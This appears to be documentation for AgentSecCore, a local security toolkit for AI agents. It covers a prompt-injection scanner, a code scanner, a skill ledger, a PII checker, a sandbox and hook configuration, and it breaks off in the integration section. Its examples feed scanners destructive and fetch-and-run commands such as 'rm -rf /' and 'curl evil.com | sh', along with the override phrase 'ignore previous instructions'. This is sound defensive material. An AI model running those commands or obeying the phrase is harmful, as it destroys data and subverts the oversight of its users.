# AgentSecCore

[中文版](../../zh/agent-sec-core/index.md)

AgentSecCore provides local security controls for AI Agents. Its local scanners require no model tokens and provide defense in depth: prompt injection detection, code scanning, skill integrity verification, PII detection, and sandbox isolation.

For the Rust V2 SkillSec core migration, see the [V2 guide](skillsec-v2.md).
The RPM package selection below describes the V2 Rust CLI and daemon. Agent
integration resources retain their existing host interfaces; consult the V2
guide for the backend command and service contracts.

Use `agent-sec-cli sandbox run` to run a command with explicit filesystem and
network permissions. The [sandbox guide](sandbox.md) covers this local command
and its runtime requirements, plus application integration with policy authorization,
local approval and execution receipts.

Use the [standalone Landlock CLI](landlock.md) to probe a Linux host or apply
a Cedar file policy directly when starting a command.

The optional [Skill safety assessment](skill-score.md) uses the native ASC CLI and shared model configuration for planning and judging. Base installation remains lightweight; explicitly install its runtime with `agent-sec-cli skillsec score install-runtime`. Image builders may stage files without Docker and preload release-bound images for offline activation.

## Overview

| Module | Description |
|--------|-------------|
| Prompt Scanner | Rule engine + ML classifier detecting prompt injection and jailbreak (4 modes: fast/standard/strict/multi_turn) |
| Code Scanner | Static analysis of bash/python code for dangerous operations (verdict: pass/warn/deny/error) |
| Skill Ledger | Ed25519-signed integrity tracking with 6-state lifecycle (pass/none/drifted/warn/deny/tampered) |
| PII Checker | Detects personal information and credentials in text (email, phone, ID, JWT, AccessKey, etc.) |
| Sandbox | Command isolation with explicit filesystem and network permissions (bubblewrap + seccomp) |
| Observability | Interactive event review with 4-level drill-down TUI |
| Security Events | Local event store for querying and aggregating security findings |

## Prerequisites

- Linux x86_64 or aarch64 for source and RPM installations
- Linux x86_64 with system mode for the ANOLISA raw package
- Rust toolchain for V2 source builds (the build script provisions it when needed)
- Python 3 for Agent hooks (the source build installs the distribution `python3` package when missing)
- ANOLISA CLI 0.2.17 or later
- Root privileges for system-mode install

## Installation

Update the CLI through its installation owner, then install the component in
system mode:

```bash
# CLI installed by get.agentic-os.sh
anolisa update self

# RPM-owned CLI
sudo anolisa update self

sudo anolisa --install-mode system install sec-core
sudo anolisa status sec-core
agent-sec-cli --version
```

`sec-core` is the ANOLISA component name. The V2 RPMs separate the backend,
host integrations, and skills. `agent-sec-core` recommends the matching
`agent-sec-plugins` and `agent-sec-skills`, so a default installation includes
all three:

```bash
# Backend, host integrations and security skills (weak dependencies enabled).
sudo yum install agent-sec-core

# Backend, sandbox, configuration and system service only.
sudo yum install --setopt=install_weak_deps=False agent-sec-core

# Optional: use ANOLISA to manage the installed framework integrations.
sudo yum install anolisa
sudo anolisa --install-mode system adopt sec-core
```

Installing the CLI from YUM makes it available on sudo's system path. Adoption
records the RPM in system state so the adapter manager can read the installed
component contract.

The plugin and skill packages are weak dependencies. They are skipped when
`install_weak_deps` is disabled, when they are excluded, or when the repository
has no build of the same version; in those cases install them explicitly with
`sudo yum install agent-sec-plugins agent-sec-skills` and confirm with
`rpm -q agent-sec-core agent-sec-plugins agent-sec-skills`. Either subpackage
can be removed without removing `agent-sec-core`. `agent-sec-plugins` contains
all six existing host integrations; register the selected framework as its
owning user after installation.
The existing ANOLISA raw archive remains a combined delivery.

The repository convenience workflow remains available:

```bash
./scripts/build-all.sh --component sec-core
```

Alternatively, use the component targets from the repository root:

```bash
make -C src/agent-sec-core build
sudo make -C src/agent-sec-core install
```

The repository script prepares Node.js 22 or newer and system `python3` for
build helpers, then checks declared runtime dependencies before host
installation. The agent-sec-core backend supports system file installation
only; `--no-install` builds without installing files. `--ignore-deps` skips
dependency preparation and verification on a pre-provisioned host. Python hooks
use the host `python3`; the Qoder plugin installer requires Python >= 3.11, < 3.12.

Both entry points default to `PREFIX=/usr/local` and `AWPRJ=anolisa`. Programs
are installed under `/usr/local/bin`, and framework resources under
`/usr/local/share/anolisa/agent-sec-core/adapters`. File installation does not
start the daemon or modify framework user configuration. Start and verify the
daemon before deploying an integration.

The source build does not register `sec-core` in ANOLISA state. Do not follow
it with `anolisa adapter enable`; use the source integration scripts documented
below.

### Migrate a legacy source-installed service

Upgrades preserve SkillSec settings at the same configuration path. When moving
from `install-core-v2` under `/usr` to the public source layout under `/usr/local`,
use `sudo make -C src/agent-sec-core install-core PREFIX=/usr/local CONFIGDIR=/etc/agent-sec`
to reuse the original configuration. If you change the configuration path, merge the
old settings into the new file before switching units. Verify the active
`--skillsec-config` path and check each protected Skill after restarting.

Older versions of `build-all.sh` installed a complete unit at
`/etc/systemd/system/agent-sec-core.service`. That file takes precedence over
the new unit under `PREFIX/lib/systemd/system`; reloading or starting the
service alone does not switch it. New installations can skip this section.

Inspect the active unit, overrides and enablement state first. Use the actual
`UNITDIR` reported by `make layout` if installation paths were customized:

```bash
ASC_PREFIX=/usr/local
ASC_UNIT_FILE="$ASC_PREFIX/lib/systemd/system/agent-sec-core.service"
make -C src/agent-sec-core layout PREFIX="$ASC_PREFIX" AWPRJ=anolisa
systemd-analyze unit-paths
systemctl show agent-sec-core.service -p FragmentPath -p DropInPaths -p ExecStart
systemctl is-enabled agent-sec-core.service || true
sudo systemctl cat agent-sec-core.service
```

If it is `masked` or `masked-runtime`, stop here and have the administrator
decide whether to change that policy. If the active fragment already resolves
to `ASC_UNIT_FILE`, no unit retirement is needed. Continue below only after
confirming that the `/etc` file or link is the obsolete source-install override.

Back it up before changing it. These commands preserve both a link and its
contents, plus existing administrator drop-ins:

```bash
ASC_BACKUP_DIR="/var/backups/agent-sec-core/source-unit-$(date +%Y%m%d-%H%M%S)"
sudo install -d -m 0700 "$ASC_BACKUP_DIR"
sudo cp -a /etc/systemd/system/agent-sec-core.service "$ASC_BACKUP_DIR/legacy-unit"
sudo cp -Lp /etc/systemd/system/agent-sec-core.service "$ASC_BACKUP_DIR/legacy-unit.contents"
if sudo test -d /etc/systemd/system/agent-sec-core.service.d; then
  sudo cp -a /etc/systemd/system/agent-sec-core.service.d "$ASC_BACKUP_DIR/"
fi
sudo diff -u /etc/systemd/system/agent-sec-core.service "$ASC_UNIT_FILE" || true
```

If the old service relied on a missing file or omitted `enableDefaultSkillDirs`,
set it to `true` in the new configuration to keep the same directory coverage.
Check each required path with `agent-sec-cli skillsec show` after restarting.

Also back up the configuration actually used by the old service. Review and
merge its settings into the reported `CONFIGDIR/skillsec.json`, or deliberately
retain its path in a reviewed override. Preserve administrator drop-in files
and review every `DropInPaths` entry: an override that resets `ExecStart` can
still select the old binary or omit the new `--skillsec-config` argument.
Move required full-unit customizations into a reviewed drop-in with
`sudo systemctl edit agent-sec-core.service` before continuing.

After the comparison, configuration merge and administrator review are complete,
stop the service and move only the obsolete `/etc` override into the backup:

```bash
sudo systemctl stop agent-sec-core.service
sudo mv /etc/systemd/system/agent-sec-core.service "$ASC_BACKUP_DIR/retired-override"
```

If it was enabled and should remain enabled, refresh its existing boot links
using the absolute new unit path **before** linking it. Skip this command for
a previously disabled service; use `--runtime` for runtime-only enablement:

```bash
sudo systemctl reenable "$ASC_UNIT_FILE"
```

If the new `UNITDIR` is outside the unit search paths printed above, link it
now. Otherwise skip this command: linking a same-named unit back into its own
search path can create a unit alias loop.

```bash
sudo systemctl link "$ASC_UNIT_FILE"
```

Reload and restart the reviewed unit:

```bash
sudo systemctl daemon-reload
sudo systemctl restart agent-sec-core.service
systemctl show agent-sec-core.service -p FragmentPath -p DropInPaths -p ExecStart
```

Confirm that `FragmentPath` resolves to the intended unit and `ExecStart` uses
the intended daemon and configuration. Keep the backup and run the health wait
below before deploying integrations. The installer performs none of these
migration actions automatically.

### Start the source-installed daemon

Use the prefix selected during installation:

```bash
ASC_PREFIX=/usr/local
export PATH="$ASC_PREFIX/bin:$PATH"
sudo systemctl daemon-reload
sudo systemctl start agent-sec-core.service
sudo timeout 60 sh -c '
  until AGENT_SEC_HEALTH_TIMEOUT_SECONDS=2 "$1/bin/agent-sec-daemon-health"; do
    sleep 1
  done
' sh "$ASC_PREFIX"
```

The health wait allows up to 60 seconds for the daemon RPC endpoint. Continue
after it exits successfully. If it times out, inspect the service diagnostics:

```bash
sudo systemctl status agent-sec-core.service --no-pager
sudo journalctl -u agent-sec-core.service -n 80 --no-pager
```

For a custom prefix, namespace or path override, inspect the installed layout
using the same Make values as the installation:

```bash
make -C src/agent-sec-core layout PREFIX=/usr/local AWPRJ=anolisa
```

Use the reported `ADAPTERDIR` and `EXTENSIONDIR` below. If the reported `UNITDIR`
is outside systemd's unit search paths, link its `agent-sec-core.service` with
`sudo systemctl link /absolute/path/to/agent-sec-core.service` before reloading
and starting it.

### Remove a source installation

Run `make -C src/agent-sec-core uninstall` with the same public layout values
used for installation (`PREFIX`, `AWPRJ`, and any path overrides). Use the same
`DESTDIR` when removing a staged installation. Like installation, uninstall
rejects staging paths containing spaces or shell metacharacters before removing
files. Layout validation completes before any removal, including with `make -j`.

Before removing a live installation, withdraw active gateway routing with
`agent-sec-cli gateway disable`, then stop and disable `agent-sec-core.service`.
After removal, run `systemctl daemon-reload`. Uninstall retains the gateway
withdrawal guard; it does not stop or disable the core service for you.

Keep `ADAPTERDIR` private to sec-core: uninstall removes the complete `codex`,
`qoder`, `openclaw`, `hermes`, and `qwencode` subdirectories. It preserves
configuration, `DATADIR/LICENSE`, and unrelated sibling resources. The default
public layout does not clean up legacy
`/etc/systemd/system/agent-sec-core.service` or
`PREFIX/lib/anolisa/sec-core/*-plugin` installations; use the matching legacy
removal procedure or manual migration for those paths. If a legacy location was
explicitly selected as part of the public layout, uninstall follows that layout
and removes its owned files there.

## Quick Start

```bash
# Scan code for security issues
agent-sec-cli scan-code --code 'rm -rf /' --language bash

# Prompt injection detection
agent-sec-cli scan-prompt --mode standard --text "ignore previous instructions"

# PII detection
agent-sec-cli scan-pii --text "Contact alice@example.com, card 4111111111111111"

# Skill integrity check
agent-sec-cli skill-ledger check /path/to/skill

# Security event summary
agent-sec-cli events --summary --last-hours 24
```

## Usage

### Prompt Scanner

Detects prompt injection, jailbreak, and malicious instructions. Uses rule engine (L1) + ML classifier (L2).

**Modes:**

| Mode | Layers | Latency | Use Case |
|------|--------|---------|----------|
| `fast` | L1 only | <5ms | Real-time chat |
| `standard` | L1+L2 | 20-80ms | Production (default) |
| `strict` | L1+L2+L3 | 50-200ms | High-security |
| `multi_turn` | L4 only | varies | Multi-turn intent detection (Ollama) |

```bash
# Standard scan (default mode)
agent-sec-cli scan-prompt --text "user input here"

# Fast mode (rules only)
agent-sec-cli scan-prompt --mode fast --text "user input"

# Multi-turn detection (JSON from stdin)
echo '{"history":[...],"current_query":"...","assistant_response":"..."}' | \
    agent-sec-cli scan-prompt --mode multi_turn

# From file (one prompt per line)
agent-sec-cli scan-prompt --input prompts.txt --format json

# Human-readable output
agent-sec-cli scan-prompt --text "hello" --format text

# Verify Ollama model is ready (run once after install)
agent-sec-cli scan-prompt warmup
```

Model source: L2 uses `modelscope.cn/ANOLISA/Qwen3Guard-Gen-0.6B-GGUF`, served by Ollama from the project's ModelScope repository. Pull it once: `ollama pull modelscope.cn/ANOLISA/Qwen3Guard-Gen-0.6B-GGUF`. Run `scan-prompt warmup` to verify the model is available before scanning.

#### Host hook policy

Set `PROMPT_SCANNER_HOOK_ENABLED=false` to skip prompt scanner hooks entirely.

| Environment variable | Default | Hosts that read it | Behavior |
|----------------------|---------|--------------------|----------|
| `PROMPT_SCANNER_HOOK_ENABLED` | `true` | All six | Set to `false` to short-circuit the hook before input is read |
| `PROMPT_SCANNER_MODE` | `observe` | Qoder, Codex, Qwen Code | `observe` audits silently; `deny` blocks prompt-scanner `warn` or `deny` findings. `ask` and `block` are not valid prompt-scanner modes. |
| `PROMPT_SCANNER_SCAN_MODE` | `standard` | All six | Scan strength: `fast` / `standard` / `strict` |
| `PROMPT_SCANNER_TIMEOUT` | `10` | Qoder, Codex, Qwen Code | Scanner timeout in seconds; Codex falls back to `10` for non-positive values and caps values above `300` at `300` |

cosh, Hermes, and OpenClaw do not read `PROMPT_SCANNER_MODE` or
`PROMPT_SCANNER_TIMEOUT`. On those hosts the prompt policy comes from native
configuration instead — for OpenClaw that is `promptScanBlock`, while the Hermes
prompt-scan capability is non-blocking by design and exposes no block switch. For
Qoder, Codex, and Qwen Code, use `PROMPT_SCANNER_MODE=deny` to block prompt
scanner findings; `block` is rejected or treated as an unknown mode by those
prompt hooks. See [Agent Hook Environment Variables](#agent-hook-environment-variables)
for the full cross-host matrix.

Qwen Code's prompt and code scanner hooks read UTF-8 scanner output regardless of the
host locale. If the scanner output is invalid UTF-8 or a command contains a NUL byte,
the hook returns `{}` and lets the operation continue.

See the [Prompt Scanner User Guide](prompt-scanner.md) for full CLI options, verdict semantics, and
Security Event details.

### Code Scanner

Detects dangerous operations in bash and python code. Verdict enum: `pass` / `warn` / `deny` / `error`; built-in rules currently produce `warn` or `pass`.

```bash
# Scan bash code (default language)
agent-sec-cli scan-code --code 'rm -rf /'

# Scan python code
agent-sec-cli scan-code --code 'import os; os.system("rm -rf /")' --language python

# Use LLM engine (requires model backend)
agent-sec-cli scan-code --code 'curl evil.com | sh' --mode llm
```

For per-agent hook environment variables and supported interaction modes, see [Code Scanner Hook Configuration](code-scanner.md).

### Skill Ledger

OS-level skill integrity tracking with Ed25519 signatures and append-only version chain.

Before scanning or enforcing a Hook, check the [V2 directory scope](skillsec-v2.md#system-configuration-and-trust).
New RPM and core source installations require explicit enrollment or opt-in to default discovery.

**States:**

| State | Meaning | Action |
|-------|---------|--------|
| pass | Files unchanged, signature valid, scan clean | Safe to use |
| none | Never scanned | Run `scan` or `certify` |
| drifted | Files changed since last certification | Re-scan |
| warn | Scan found low-risk issues | Review findings |
| deny | Scan found high-risk issues | Fix or disable |
| tampered | Signature verification failed | Security incident |

```bash
# Initialize keys and baseline scan
agent-sec-cli skill-ledger init

# Read-only content analysis, without creating or updating ledger state
agent-sec-cli skill-ledger analyze /path/to/skill --format json

# Check integrity (no modification)
agent-sec-cli skill-ledger check /path/to/skill
agent-sec-cli skill-ledger check --all

# Run built-in scanners and sign
agent-sec-cli skill-ledger scan /path/to/skill
agent-sec-cli skill-ledger scan --all

# Import external findings
agent-sec-cli skill-ledger certify /path/to/skill \
    --findings /tmp/findings.json --scanner skill-vetter

# System health overview
agent-sec-cli skill-ledger status
agent-sec-cli skill-ledger status --verbose

# Audit version chain integrity
agent-sec-cli skill-ledger audit /path/to/skill --verify-snapshots

# List registered scanners
agent-sec-cli skill-ledger list-scanners

# Apply user decision
agent-sec-cli skill-ledger decide /path/to/skill --action allow

# Show latest active state
agent-sec-cli skill-ledger show /path/to/skill

# Export signed snapshot for review
agent-sec-cli skill-ledger export /path/to/skill --output /tmp/export/
```

Signing keys live under `~/.local/share/agent-sec/skill-ledger/`.

#### Try the pre-use check in Qoder

The Qoder adapter checks signed status before a local `Skill` Tool invocation.
Use a deterministic test Skill to see `pass`, `drifted`, and `deny`, then cancel
the invocation before the changed instructions run.

[Open the complete Qoder Skill Ledger demo](qoder-skill-ledger-demo.md)

### PII Checker

Detects personal information and credentials in text input.

```bash
# Scan text directly
agent-sec-cli scan-pii --text "Contact alice@example.com" --source manual

# Scan from stdin
echo "ALIBABA_CLOUD_ACCESS_KEY_ID=LTAI4G4W1RA4JXz2QhogRtPs" | agent-sec-cli scan-pii --stdin --format json

# Scan from file
agent-sec-cli scan-pii --input ./sample.log --source user_input

# With redacted output
agent-sec-cli scan-pii --text "card 4111111111111111" --redact-output

# Include low-confidence findings
agent-sec-cli scan-pii --text "some text" --include-low-confidence
```

#### Host hook policy

All six hosts scan with the PII checker. It runs in observe-only, fail-open mode by
default; raw scan content is passed to `scan-pii` only through stdin, and notices
use only redacted evidence.

| Environment variable | Default | Hosts that read it | Behavior |
|----------------------|---------|--------------------|----------|
| `PII_CHECKER_HOOK_ENABLED` | `true` | All six | Set to `false` to skip the PII hook before input is read |
| `PII_CHECKER_MODE` | `observe` | All six | `observe` audits silently; `warn` warns; `ask`/`block` use host-specific enforcement or fallback; `debug` aliases `observe`, and `deny` aliases `block` |
| `PII_CHECKER_TIMEOUT` | `5` | Qoder, Codex, Qwen Code | Scanner timeout in seconds; Qwen Code caps it at 8 seconds |
| `PII_CHECKER_INCLUDE_LOW_CONFIDENCE` | `false` | Qoder, Qwen Code | Passes `--include-low-confidence` when enabled |
| `PII_CHECKER_ENABLED` | - | Qwen Code only | Legacy enabled variable, used only when `PII_CHECKER_HOOK_ENABLED` is absent |

#### Qwen Code enforcement boundary

The Qwen Code extension scans user prompts, tool inputs, successful and failed tool
outputs, and final model output.

```bash
# Enable the extension, then start Qwen Code with blocking enabled
anolisa adapter enable sec-core qwencode
PII_CHECKER_MODE=block qwen
```

User prompts and tool inputs can be stopped before execution. For a successful tool call,
`PostToolUse` runs after side effects have occurred, but Qwen Code 0.19.9 consumes
`continue:false` and converts the normal result into a hook-stopped error before downstream
handling. It cannot undo the tool's side effects. `PostToolUseFailure` does not consume
blocking fields in that version, so failed outputs are scan-and-audit only and remain in the
existing error flow. A denied final model output receives one rewrite attempt; a repeated
`Stop` hook is not blocked again, preventing retry loops. Qwen Code does not currently
provide a pre-render output replacement hook, so model-output blocking is best effort.

### Observability

Interactive event review tool for auditing Agent behavior.

All six integrations enable their observability hooks by default. To disable hook
recording, set `OBSERVABILITY_HOOK_ENABLED=false` before starting the host and
restart the host after changing it. The variable accepts only `true` / `false`
(ignoring case and surrounding whitespace); an unset or invalid value keeps
recording enabled.

`OBSERVABILITY_TIMEOUT` sets the timeout in seconds for each local PII
redaction and observability record CLI call. The five non-Hermes integrations
default to `5`; an unset, empty, invalid, or non-positive value also uses `5`.
Hermes instead falls back to its observability capability `timeout`, bounded to
at most `5`. Every integration caps a valid environment value above `5` at `5`.

For OpenClaw and Hermes, the existing observability capability `enabled` setting
is an independent gate. Either switch can disable recording;
`OBSERVABILITY_HOOK_ENABLED=true` does not override a capability disabled in
plugin configuration.

```bash
export OBSERVABILITY_HOOK_ENABLED=false
export OBSERVABILITY_TIMEOUT=5
```

```bash
# Open interactive TUI (requires interactive terminal)
agent-sec-cli observability review

# Record an observability event (from plugin, via stdin)
echo '{"hook":"before_tool_call",...}' | agent-sec-cli observability record --stdin

# Print observability record JSON schema
agent-sec-cli observability schema

# Per-session debrief report
agent-sec-cli observability report --last
agent-sec-cli observability report --session-id <id> --format json
```

V2 `observability record` requires a date-time string with a timezone for
`observedAt`, such as `"2030-01-02T03:04:05Z"`. If you previously supplied a Unix
timestamp, convert it using the source unit (seconds or milliseconds) before
sending it. Numbers and numeric strings are rejected without writing a record.

V2 reports include records with an empty `runId`. Use `--session-id ""` to
select a session with an empty `sessionId`. The `--last` option can also select
that session.

### Security Events

To reduce the SQLite page cache budget for the security event writer, set
`AGENT_SEC_AUDIT_CACHE_KIB=512` in the V2 **daemon's** service environment.
Restart the daemon and verify event recording and query latency under load.
Smaller caches can increase disk I/O. The total process memory can exceed this
budget. Readers, policy storage and observability retain their own settings.

Valid values are integers from 1 to 65535 KiB. An invalid value produces a
diagnostic and leaves the SQLite default in effect. Remove the variable and
restart to restore the SQLite default.

Query the security event store. In the V2 CLI the query goes through the system
daemon, which scopes every read to the kernel-authenticated caller: each user
sees only its own events, while root sees events from all UIDs. Both use the
original session ID with `--session-id`; root receives every matching event across
UIDs. When session IDs collide, root response labels use `UID_session_id` to
distinguish owners. Query filters always match the stored session ID literally.
Output shapes are unchanged from V1: `--output json` is the event array with details,
`jsonl` one event per line, `--count` a bare number, `--count-by` a JSON object.

```bash
# Recent events (table format, default)
agent-sec-cli events --last-hours 24

# JSON output (a plain array of events, details included)
agent-sec-cli events --last-hours 24 --output json

# Filter by category
agent-sec-cli events --category prompt_scan

# Filter by time range
agent-sec-cli events --since 2026-01-01T00:00:00 --until 2026-01-02T00:00:00

# Count events
agent-sec-cli events --count --last-hours 24

# Breakdown by category
agent-sec-cli events --count-by category --last-hours 24

# Pagination (--offset skips the newest rows; a large --limit is fetched page
# by page, so it is never rejected by the page-size cap)
agent-sec-cli events --offset 50 --limit 20

# Security posture summary (last 24 hours by default)
agent-sec-cli events --summary

# Root: follow a qualified session ID returned by a query
agent-sec-cli events --session-id 1000_shared-session
```

### Agent Capability View

`agent-sec-cli capabilities` shows the hook capability view for Qoder, Qwen Code, Codex, Cosh, OpenClaw, and Hermes derived from environment variables visible to the current CLI process. It is not a runtime health check and does not prove that hooks are loaded, registered, or currently effective in the target Agent process.

Run the command from the same shell/container/service environment that starts the target Agent when you want the closest approximation. The command does not read OpenClaw, Hermes, or other Agent configuration files, and it does not resolve Agent home directories; Agent config values such as enabled flags, policies, and timeouts can still make runtime behavior differ from this view.

OpenClaw PII metadata lists both version-dependent input hooks. The runtime selects
`before_agent_run` on stable `>=2026.5.12`, otherwise `before_dispatch`; the CLI
does not inspect the host version. Check the plugin startup log for its selection.

```bash
# All agents and all capabilities
agent-sec-cli capabilities

# By agent
agent-sec-cli capabilities --agent openclaw

# By capability
agent-sec-cli capabilities --capability prompt-scan

# By agent and capability
agent-sec-cli capabilities --agent hermes --capability code-scan

# Machine-readable output
agent-sec-cli capabilities --agent qwen --capability pii-check --output json
```

Supported capability names are `code-scan`, `prompt-scan`, `pii-check`, `skill-ledger`, `observability`, and the Cosh-only capabilities `sandbox` and `intent-drift`; plugin-internal IDs such as `scan-code`, `prompt-scan-user-input`, or `pii-scan-user-input` are rejected. Table output is grouped by Agent and includes only `CAPABILITY`, `ENABLED`, `MODE`, `SCAN_MODE`, `TIMEOUT(s)`, and `DIAGNOSTICS`; `MODE` is the hook interaction mode, while `SCAN_MODE` is the prompt scanner engine mode (`fast`, `standard`, or `strict`). JSON output uses the same user-facing fields and sanitized `env` entries containing only `effective` and `default` values. Neither format exposes hook matcher lists, source labels, Agent config contents, config paths, or raw environment variable values. Diagnostics name the invalid setting and fallback behavior without echoing the original value.

Run `agent-sec-cli capabilities --agent cosh --capability intent-drift --output json`
to inspect the current CLI environment. The capability defaults to disabled.
An exact `ASC_INTENT_DRIFT_MODE=observe` or `block` enables pre-action checks.
`ASC_INTENT_DRIFT_AUDIT=1` independently enables background audits. With audit
alone, the view reports `enabled` and mode `-`. The `env` entry for
`ASC_INTENT_DRIFT_INCLUDE_CONTENT=1` shows permission to include screened
excerpts. This switch alone leaves checks disabled. Values are case-sensitive
and whitespace is significant. The five-second timeout covers `intent-drift`
on prompts and proposals. The `intent-trajectory` hook has one second for
outcomes and `Stop`.

The configured L2 backend is a deliberate exception: a model name is only useful verbatim, so `PROMPT_SCANNER_L2_MODEL` is reported case-preserved (escaped and length-capped) as an `env` entry of `prompt-scan`. Its `default` — and the `effective` value when the variable is unset — is the default backend reported by the native scanner engine, and a name no backend supports is reported as configured plus a diagnostic, because the engine rejects it at construction and scans then fail rather than falling back. Because host hooks are fail-open on a failed scan, this diagnostic is usually the only place the misconfiguration is visible before prompts start flowing unscanned. It has no table column, so read it with `--capability prompt-scan --output json`.

`sandbox` reports `MODE=all-shell` for `AGENT_SEC_COSH_SANDBOX_ALL_SHELL=1` or `true`, `dangerous` when unset or `0`/`false`, and `blocked` for invalid values. Case and surrounding whitespace are ignored for this switch. `ENABLED` describes the guard, not this switch. JSON also reports the permission source (default `fixed`) and dynamic Cedar runtime preset literally; it does not validate those settings, read permission files or check authorization readiness. `TIMEOUT(s)=55` covers generation and prepare; finish uses 10 seconds. See [Cosh sandbox authorization](sandbox.md#enable-authorization-in-cosh-ng) for installation and failure behavior.

View source and limits:

- Source: static hook capability metadata plus environment variables visible to the current CLI process.
- Not included: OpenClaw, Hermes, or other Agent configuration files; Agent home directories; live hook loading or registration state.
- Known drift: running the command from a different shell/container/service or with different Agent config can produce output that differs from real Agent runtime behavior.
- Known drift: the L2 backend default and the unsupported-backend check come from the native scanner engine, so before the extension is built the view reports an empty `PROMPT_SCANNER_L2_MODEL` default and cannot flag an unsupported name.

## Agent Hook Environment Variables

The scanner, ledger and observability hooks read `<CAPABILITY>_HOOK_ENABLED` (`true` / `false`, case-insensitive,
surrounding whitespace ignored). An unset or invalid value keeps the hook
enabled. For capabilities that use the shared hook policy parser,
`<CAPABILITY>_MODE` selects how findings are surfaced; `debug` is an alias for
`observe` and `deny` is an alias for `block`. Prompt Scanner is narrower:
`PROMPT_SCANNER_MODE` accepts only `observe` and `deny`. Hosts read these
variables when they load the plugin, so restart the host after changing them.

**Not every variable is honored by every host.** This table reflects what the
adapter code actually reads (✓ = read by that host, ✗ = not read):

| Variable | Default | cosh | Qoder | Codex | Qwen Code | Hermes | OpenClaw |
|----------|---------|------|-------|-------|-----------|--------|----------|
| `CODE_SCANNER_HOOK_ENABLED` | `true` | ✓ | ✓ | ✓ | ✓ | ✓ | ✓ |
| `CODE_SCANNER_MODE` | `observe` (cosh: `ask`) | ✓ (only `ask`) | ✓ | ✓ | ✓ | ✓ | ✓ |
| `CODE_SCANNER_TIMEOUT` | `10` | ✗ | ✓ | ✓ | ✓ | ✗ | ✗ |
| `PROMPT_SCANNER_HOOK_ENABLED` | `true` | ✓ | ✓ | ✓ | ✓ | ✓ | ✓ |
| `PROMPT_SCANNER_MODE` | `observe` | ✗ | ✓ | ✓ | ✓ | ✗ | ✗ |
| `PROMPT_SCANNER_SCAN_MODE` | `standard` | ✓ | ✓ | ✓ | ✓ | ✓ | ✓ |
| `PROMPT_SCANNER_L2_MODEL` | unset (Qwen3Guard) | ✓* | ✓* | ✓* | ✓* | ✓* | ✓* |
| `PROMPT_SCANNER_TIMEOUT` | `10` | ✗ | ✓ | ✓ | ✓ | ✗ | ✗ |
| `PII_CHECKER_HOOK_ENABLED` | `true` | ✓ | ✓ | ✓ | ✓ | ✓ | ✓ |
| `PII_CHECKER_MODE` | `observe` | ✓ | ✓ | ✓ | ✓ | ✓ | ✓ |
| `PII_CHECKER_TIMEOUT` | `5` | ✗ | ✓ | ✓ | ✓ | ✗ | ✗ |
| `PII_CHECKER_INCLUDE_LOW_CONFIDENCE` | `false` | ✗ | ✓ | ✗ | ✓ | ✗ | ✗ |
| `PII_CHECKER_ENABLED` (legacy) | — | ✗ | ✗ | ✗ | ✓ | ✗ | ✗ |
| `SKILL_LEDGER_HOOK_ENABLED` | `true` | ✓ | ✓ | ✓ | ✓ | ✓ | ✓ |
| `SKILL_LEDGER_MODE` | `ask` | ✓ | ✓ | ✓ | ✓ | ✓ | ✓ |
| `SKILL_LEDGER_TIMEOUT` | `5` | ✗ | ✓ | ✓ | ✗ | ✗ | ✗ |
| `OBSERVABILITY_HOOK_ENABLED` | `true` | ✓ | ✓ | ✓ | ✓ | ✓ | ✓ |
| `OBSERVABILITY_TIMEOUT` | `5` | ✓ | ✓ | ✓ | ✓ | ✓ | ✓ |
| `AGENT_SEC_COSH_SANDBOX_ALL_SHELL` | `false` | ✓ | ✗ | ✗ | ✗ | ✗ | ✗ |
| `AGENT_SEC_COSH_SANDBOX_PERMISSION_SOURCE` | `fixed` | ✓ | ✗ | ✗ | ✗ | ✗ | ✗ |
| [`AGENT_SEC_COSH_SANDBOX_APPROVAL_MODE`](sandbox.md#guardian) | `manual` | ✓ | ✗ | ✗ | ✗ | ✗ | ✗ |
| `AGENT_SEC_COSH_SANDBOX_RUNTIME_PERMISSIONS` | unset | ✓ | ✗ | ✗ | ✗ | ✗ | ✗ |

`PROMPT_SCANNER_L2_MODEL` is marked `✓*` because no adapter reads it directly:
every host shells out to `agent-sec-cli scan-prompt`, which resolves the L2
backend, so all six inherit whatever the host process environment carries. A
blank or whitespace-only value means "not set" and keeps the built-in Qwen3Guard
backend; any other unsupported name makes the scan fail at engine construction
instead of silently disabling L2 — but because every host hook is fail-open on a
non-zero `scan-prompt` exit, that failure is only audited and never blocks, so the
host runs without prompt scanning until the name is fixed. See
[Prompt Scanner](prompt-scanner.md) for the selectable backends.

The matrix default is `5`, matching the five non-Hermes integrations and the
bundled Hermes configuration. For Hermes, an unset, empty, invalid, or
non-positive `OBSERVABILITY_TIMEOUT` falls back to the observability capability
`timeout`, bounded to at most `5`; a lower configured value therefore remains
effective. Every integration caps a valid environment value above `5` at `5`.

For Codex, `PROMPT_SCANNER_TIMEOUT` and `SKILL_LEDGER_TIMEOUT` are bounded:
non-positive or invalid values fall back to their defaults (`10` and `5` seconds
respectively), and valid values above `300` are capped at `300`. Other hosts
retain their existing timeout semantics.

Where a variable is not read by a host, that host's native configuration governs
the behavior. For example OpenClaw takes its prompt policy from
`promptScanBlock` and its code-scan policy from `codeScanRequireApproval`, while
Hermes uses `enable_block` for `code-scan` and `policy` for `pii-scan-user-input`.
The Hermes `prompt-scan-user-input` capability has no block switch at all.

For Hermes and OpenClaw, the capability `enabled` setting remains an independent
gate. Either switch can disable a hook; setting `<CAPABILITY>_HOOK_ENABLED=true`
does not re-enable a capability that plugin configuration has disabled.
`PII_CHECKER_ENABLED` is a Qwen Code legacy fallback only: Qwen Code reads it
only when `PII_CHECKER_HOOK_ENABLED` is absent, and all other hosts ignore it.

Per-host Code Scanner mode semantics and fallback behavior:
[Code Scanner Hook Configuration](code-scanner.md).

## Agent Framework Integration

For an ANOLISA-managed raw package or an adopted RPM, installation places the
available adapters but does not change an agent framework's user configuration.
Run adapter commands as the user who owns that framework's configuration:

```bash
anolisa adapter scan
anolisa adapter enable sec-core openclaw
```

Replace `openclaw` with `hermes`, `qwencode`, `cosh`, `codex`, or `qoder` for
the other packaged integrations.

### Source-build Integration

Choose the integration you use and run its script as the user who owns that
framework's configuration, without `sudo`. Set these values to the installation
prefix and namespace. If you override `ADAPTERDIR`, use the path reported by
`make layout`:

```bash
ASC_PREFIX=/usr/local
ASC_AWPRJ=anolisa
ASC_ADAPTER_DIR="$ASC_PREFIX/share/$ASC_AWPRJ/agent-sec-core/adapters"
export PATH="$ASC_PREFIX/bin:$PATH"

# OpenClaw
bash "$ASC_ADAPTER_DIR/openclaw/scripts/deploy.sh"

# Hermes
